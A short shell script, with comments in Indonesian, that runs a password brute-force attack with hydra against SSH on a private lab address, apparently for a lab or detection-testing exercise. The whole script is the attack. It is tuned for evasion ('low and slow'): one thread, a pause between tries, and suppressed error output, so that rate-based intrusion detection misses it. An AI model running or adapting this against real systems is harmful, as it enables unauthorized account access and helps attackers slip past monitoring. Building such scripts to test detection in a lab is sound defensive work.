#!/bin/sh
# Evasion: brute force satu alur dengan jeda panjang (low and slow), daftar pendek.
T=172.30.0.10
echo "slow brute mulai $(date +%T)"
hydra -l labuser -P /lab/wordlist_slow.txt -t 1 -W 3 "ssh://$T" 2>/dev/null || true
echo "slow brute selesai $(date +%T)"
